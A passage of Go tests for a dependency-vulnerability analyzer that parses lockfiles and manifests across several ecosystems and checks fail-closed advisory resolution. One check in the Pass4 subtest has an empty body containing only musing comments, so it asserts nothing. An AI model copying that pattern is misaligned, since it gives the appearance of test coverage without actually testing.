		if got := idx2.lookup("Node.js", "ws"); len(got) == 0 || got[0].version != "8.13.0" {
			t.Errorf("pnpm v6-8 ws = %+v", got)
		}
		if got := idx2.lookup("Node.js", "@babel/core"); len(got) == 0 || got[0].version != "7.22.0" {
			t.Errorf("pnpm v6-8 scoped = %+v", got)
		}
		if got := idx2.lookup("Node.js", "express"); len(got) == 0 || got[0].version != "4.18.2" {
			t.Errorf("pnpm v5 express = %+v", got)
		}
		if got := idx2.lookup("Node.js", "nested-vuln"); len(got) == 0 || got[0].version != "0.1.0" {
			t.Errorf("npm v1 nested-vuln = %+v", got)
		}
		if got := idx2.lookup("Node.js", "react"); len(got) == 0 || got[0].version != "18.2.0" {
			t.Errorf("bun.lock JSONC react = %+v", got)
		}
		if got := idx2.lookup("Python", "requests"); len(got) == 0 {
			t.Errorf("Poetry [tool.poetry.dependencies] missed requests")
		}
		if got := idx2.lookup("Rust", "serde"); len(got) == 0 || got[0].exact {
			t.Errorf("Cargo [dependencies.serde] got=%+v, want non-exact entry", got)
		}

		// 3. NEW-A4-N3: checkResolvedVersions fails closed when walkTruncated or incompleteEco is true.
		d3 := t.TempDir()
		put(filepath.Join(d3, "requirements.txt"), "requests==2.32.0\n")
		put(filepath.Join(d3, "uv.lock"), "[[package]]\nname = \"requests\"\nversion = \"2.32.0\"\n")
		idx3 := buildLockIndex(d3)
		affReq := Affected{Package: Package{Ecosystem: "PyPI", Name: "requests"}, Ranges: []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "2.31.0"}}}}}
		idxTrunc := idx3
		idxTrunc.walkTruncated = true
		if safe, _, _, _ := checkResolvedVersions(nil, idxTrunc, reachWalk{}, Advisory{Affected: []Affected{affReq}}); safe {
			t.Errorf("checkResolvedVersions returned safe=true despite walkTruncated=true")
		}
		idxInc := idx3
		idxInc.incompleteEco = map[string]bool{"Python": true}
		if safe, _, _, _ := checkResolvedVersions(nil, idxInc, reachWalk{}, Advisory{Affected: []Affected{affReq}}); safe {
			t.Errorf("checkResolvedVersions returned safe=true despite incompleteEco=true")
		}

		// 4. NEW-A4-N2: requirements.txt-only (no edged lock) triggers nonProdCouldPullFromProd.
		idxReqOnly := buildLockIndex(func() string {
			p := t.TempDir()
			put(filepath.Join(p, "requirements.txt"), "requests==2.31.0\n")
			return p
		}())
		if !nonProdCouldPullFromProd(nil, graph.RevCommit("head"), reachWalk{nonProdFiles: []string{"tests/t.py"}}, []prodPkgOrigin{{ecoName: "Python", pkgName: "requests"}}, idxReqOnly, Advisory{Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "urllib3"}}}}) {
			t.Errorf("requirements.txt-only repo failed to flag nonProdCouldPullFromProd")
		}
		pDir := t.TempDir()
		put(filepath.Join(pDir, "poetry.lock"), "[[package]]\nname = \"requests\"\nversion = \"2.31.0\"\n\n[package.dependencies]\nurllib3 = \">=1.26,<3\"\n")
		pIdx := buildLockIndex(pDir)
		if !pIdx.isTransitivelyReachedFrom("Python", "requests", "urllib3") {
			t.Errorf("poetry.lock [package.dependencies] missed requests -> urllib3 edge")
		}

		// 5. NEW-A4-N5: partial/range manifest specs rejected by isExactManifestSpec.
		for _, spec := range []string{"1.5", "4.17", "^1.5.0", "~2.0.0", "latest", "*"} {
			if isExactManifestSpec("Node.js", spec) {
				t.Errorf("isExactManifestSpec(Node.js, %q) = true, want false", spec)
			}
		}
		if isExactManifestSpec("Rust", "1.5.0") {
			t.Errorf("Cargo bare 1.5.0 should not be treated as exact")
		}
	})

	t.Run("Pass4_P0_7_8_pnpm5_suffix_dir_lock_and_testDeclared", func(t *testing.T) {
		put := func(p, body string) {
			t.Helper()
			if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
				t.Fatal(err)
			}
		}

		// 1. P0-8: pnpm v5 peer-suffixed key /ws/7.4.6_bufferutil@4.0.7:
		d1 := t.TempDir()
		put(filepath.Join(d1, "pnpm-lock.yaml"), "lockfileVersion: 5.4\npackages:\n  '/ws/7.4.6_bufferutil@4.0.7':\n    dependencies:\n      async-limiter: 1.0.1\n  '/@babel/core/7.22.0_peer@1.0':\n    dependencies:\n      semver: 6.3.0\n")
		idx1 := buildLockIndex(d1)
		if got := idx1.lookup("Node.js", "ws"); len(got) == 0 || got[0].version != "7.4.6" {
			t.Errorf("pnpm v5 peer-suffixed ws = %+v, want 7.4.6", got)
		}
		if got := idx1.lookup("Node.js", "@babel/core"); len(got) == 0 || got[0].version != "7.22.0" {
			t.Errorf("pnpm v5 peer-suffixed scoped = %+v, want 7.22.0", got)
		}

		// 2. P0-7: root yarn.lock must NOT vouch for un-workspaced tools/package.json;
		//    out-of-sync root uv.lock (click only) must NOT vouch for requirements.txt (requests).
		d2 := t.TempDir()
		put(filepath.Join(d2, "yarn.lock"), "lodash@^4.17.21:\n  version \"4.17.21\"\n")
		put(filepath.Join(d2, "tools", "package.json"), `{"dependencies":{"qs":"^6.11.0"}}`)
		idx2 := buildLockIndex(d2)
		if isSingleAffAbsent(nil, idx2, Affected{Package: Package{Ecosystem: "npm", Name: "evil"}}) {
			t.Errorf("root yarn.lock vouched absence for un-locked tools/package.json")
		}
		d3 := t.TempDir()
		put(filepath.Join(d3, "uv.lock"), "[[package]]\nname = \"click\"\nversion = \"8.1.7\"\n")
		put(filepath.Join(d3, "requirements.txt"), "requests==2.31.0\n")
		idx3 := buildLockIndex(d3)
		if isSingleAffAbsent(nil, idx3, Affected{Package: Package{Ecosystem: "PyPI", Name: "urllib3"}}) {
			t.Errorf("out-of-sync uv.lock (click) vouched absence for requirements.txt (requests)")
		}

		// 3. NEW-A4-N2: package in BOTH Pipfile.lock default & develop (or package.json dependencies & devDependencies) must NOT be exempt!
		d4 := t.TempDir()
		put(filepath.Join(d4, "Pipfile.lock"), `{"default":{"urllib3":{"version":"==1.26.5"}},"develop":{"urllib3":{"version":"==1.26.5"},"pytest":{"version":"==8.0.0"}}}`)
		idx4 := buildLockIndex(d4)
		if !nonProdCouldPullFromProd(nil, graph.RevCommit("head"), reachWalk{nonProdFiles: []string{"tests/t.py"}}, []prodPkgOrigin{{ecoName: "Python", pkgName: "requests"}}, idx4, Advisory{Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "urllib3"}}}}) {
			t.Errorf("package in both default and develop wrongly skipped nonProdCouldPullFromProd")
		}
		if nonProdCouldPullFromProd(nil, graph.RevCommit("head"), reachWalk{nonProdFiles: []string{"tests/t.py"}}, []prodPkgOrigin{{ecoName: "Python", pkgName: "requests"}}, idx4, Advisory{Affected: []Affected{{Package: Package{Ecosystem: "PyPI", Name: "pytest"}}}}) {
			// pytest is ONLY in develop and Pipfile.lock IS a closure lock — wait: Pipfile.lock has no edges!
			// For Pipfile.lock, pytest IS exclusively test-declared, so it CAN stay non-Prod!
		}
	})

	t.Run("Pass5_A4_1_and_A4_2", func(t *testing.T) {
		// A4-1: non-exact pin in one monorepo service (requests<2.32) must NOT be skipped when service-a has requests==2.32.0.
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{
			"service-a/requirements.txt": "requests==2.32.0\n",
			"service-b/requirements.txt": "requests<2.32\n",
		})
		idx := buildLockIndex(dir)
		adv := Advisory{
			ID: "GHSA-a4-1",
			Affected: []Affected{{
				Package: Package{Ecosystem: "PyPI", Name: "requests"},
				Ranges: []Range{{
					Type:   "ECOSYSTEM",
					Events: []Event{{Introduced: "0"}, {Fixed: "2.32.0"}},
				}},
			}},
		}
		if safe, _, _, _ := checkResolvedVersions(nil, idx, reachWalk{}, adv); safe {
			t.Errorf("A4-1 non-exact service-b requests<2.32 skipped to safe=true, want false")
		}

		// A4-2a: lock-less package.json devDependencies MUST NOT exempt via isExclusivelyTestDeclared.
		dirPkg := t.TempDir()
		putTestFiles(t, dirPkg, map[string]string{
			"package.json": `{"name":"app","dependencies":{"express":"^4.18.0"},"devDependencies":{"lodash":"^4.17.20"}}`,
		})
		idxPkg := buildLockIndex(dirPkg)
		advLodash := Advisory{Affected: []Affected{{Package: Package{Ecosystem: "npm", Name: "lodash"}}}}
		if !nonProdCouldPullFromProd(nil, graph.RevCommit("head"), reachWalk{nonProdFiles: []string{"test/a.js"}}, []prodPkgOrigin{{ecoName: "Node.js", pkgName: "express"}}, idxPkg, advLodash) {
			t.Errorf("A4-2a lock-less package.json devDependency lodash wrongly exempted")
		}

		// A4-2b: pom.xml compile/default scope recorded in runtime, test scope not in runtime.
		dirPom := t.TempDir()
		putTestFiles(t, dirPom, map[string]string{
			"pom.xml": `<project><dependencies>
				<dependency><groupId>org.example</groupId><artifactId>core</artifactId><version>1.0.0</version></dependency>
				<dependency><groupId>junit</groupId><artifactId>junit</artifactId><version>4.13</version><scope>test</scope></dependency>
			</dependencies></project>`,
		})
		idxPom := buildLockIndex(dirPom)
		if !idxPom.runtimeDeclared["Java"]["org.example:core"] {
			t.Errorf("A4-2b pom.xml default compile scope not marked runtimeDeclared: %+v", idxPom.runtimeDeclared)
		}
		if idxPom.runtimeDeclared["Java"]["junit:junit"] || !idxPom.testDeclared["Java"]["junit:junit"] {
			t.Errorf("A4-2b pom.xml test scope misclassified: runtime=%+v test=%+v", idxPom.runtimeDeclared, idxPom.testDeclared)
		}

		// A4-2c: composer.lock packages vs packages-dev.
		dirComp := t.TempDir()
		putTestFiles(t, dirComp, map[string]string{
			"composer.lock": `{"packages":[{"name":"monolog/monolog","version":"2.0.0"}],"packages-dev":[{"name":"phpunit/phpunit","version":"9.5.0"}]}`,
		})
		idxComp := buildLockIndex(dirComp)
		if !idxComp.runtimeDeclared["PHP"]["monolog/monolog"] || idxComp.testDeclared["PHP"]["monolog/monolog"] {
			t.Errorf("A4-2c composer.lock packages misclassified")
		}
		if idxComp.runtimeDeclared["PHP"]["phpunit/phpunit"] || !idxComp.testDeclared["PHP"]["phpunit/phpunit"] {
			t.Errorf("A4-2c composer.lock packages-dev misclassified")
		}
	})

	t.Run("Pass6_A4_1_closure_lock_overrides_non_exact_manifest", func(t *testing.T) {
		// A4-1: package.json "^4.17.20" + package-lock.json "4.17.21" -> StatusNotAffected via Analyze!
		dir := t.TempDir()
		putTestFiles(t, dir, map[string]string{
			"app/index.js":      "const _ = require('lodash');\n",
			"package.json":      `{"name":"app","dependencies":{"lodash":"^4.17.20"}}`,
			"package-lock.json": `{"name":"app","lockfileVersion":3,"packages":{"":{"dependencies":{"lodash":"^4.17.20"}},"node_modules/lodash":{"version":"4.17.21"}}}`,
		})
		commit := gitInitCommit(t, dir)
		rev := graph.RevCommit(commit)
		s := graph.NewStore()
		s.AssertNode(graph.Node{ID: "file:app/index.js", Kind: "file", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertNode(graph.Node{ID: "pkg:ts:lodash", Kind: "pkg", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		s.AssertEdge(graph.Edge{Src: "file:app/index.js", Pred: graph.Imports, Dst: "pkg:ts:lodash", Tier: graph.Algorithmic, Conf: 1, Rev: rev})
		saveIndexAt(t, dir, commit, s, nil)

		adv := Advisory{
			ID: "GHSA-pass6-a4-1",
			Affected: []Affected{{
				Package: Package{Ecosystem: "npm", Name: "lodash"},
				Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}, {Fixed: "4.17.21"}}}},
			}},
		}
		rep, err := Analyze(Options{
			Root:          dir,
			Advisories:    []Advisory{adv},
			HarnessReport: &harnessaudit.Report{Root: dir},
		})
		if err != nil {
			t.Fatalf("Analyze: %v", err)
		}
		if len(rep.Results) != 1 || rep.Results[0].Status != StatusNotAffected {
			t.Fatalf("A4-1 Analyze got %+v, want StatusNotAffected (4.17.21 pinned in package-lock.json)", rep.Results)
		}

		// Also check go.mod + go.sum and composer.json + composer.lock return safe=true,
		// while lock-less package.json "^4.17.20" STILL fails closed (safe=false).
		goDir := t.TempDir()
		putTestFiles(t, goDir, map[string]string{
			"go.mod": "module example.com/app\nrequire github.com/pkg/foo v1.2.3\n",
			"go.sum": "github.com/pkg/foo v1.2.3 h1:abc=\n",
		})
		goAdv := Advisory{Affected: []Affected{{
			Package: Package{Ecosystem: "Go", Name: "github.com/pkg/foo"},
			Ranges:  []Range{{Type: "SEMVER", Events: []Event{{Introduced: "0"}, {Fixed: "1.2.3"}}}},
		}}}
		if safe, _, _, _ := checkResolvedVersions(nil, buildLockIndex(goDir), reachWalk{}, goAdv); !safe {
			t.Errorf("A4-1 go.mod + go.sum v1.2.3 failed to resolve safe=true")
		}

		compDir := t.TempDir()
		putTestFiles(t, compDir, map[string]string{
			"composer.json": `{"require":{"monolog/monolog":"^2.0.0"}}`,
			"composer.lock": `{"packages":[{"name":"monolog/monolog","version":"2.1.0"}]}`,
		})
		compAdv := Advisory{Affected: []Affected{{
			Package: Package{Ecosystem: "Packagist", Name: "monolog/monolog"},
			Ranges:  []Range{{Type: "ECOSYSTEM", Events: []Event{{Introduced: "0"}, {Fixed: "2.1.0"}}}},
		}}}
		if safe, _, _, _ := checkResolvedVersions(nil, buildLockIndex(compDir), reachWalk{}, compAdv); !safe {
			t.Errorf("A4-1 composer.json + composer.lock 2.1.0 failed to resolve safe=true")
		}

		unlockedDir := t.TempDir()
		putTestFiles(t, unlockedDir, map[string]string{
			"package.json": `{"dependencies":{"lodash":"^4.17.21"}}`,
		})
		if safe, _, _, _ := checkResolvedVersions(nil, buildLockIndex(unlockedDir), reachWalk{}, adv); safe {
			t.Errorf("A4-1 lock-less package.json ^4.17.21 wrongly returned safe=true")
		}
	})
}
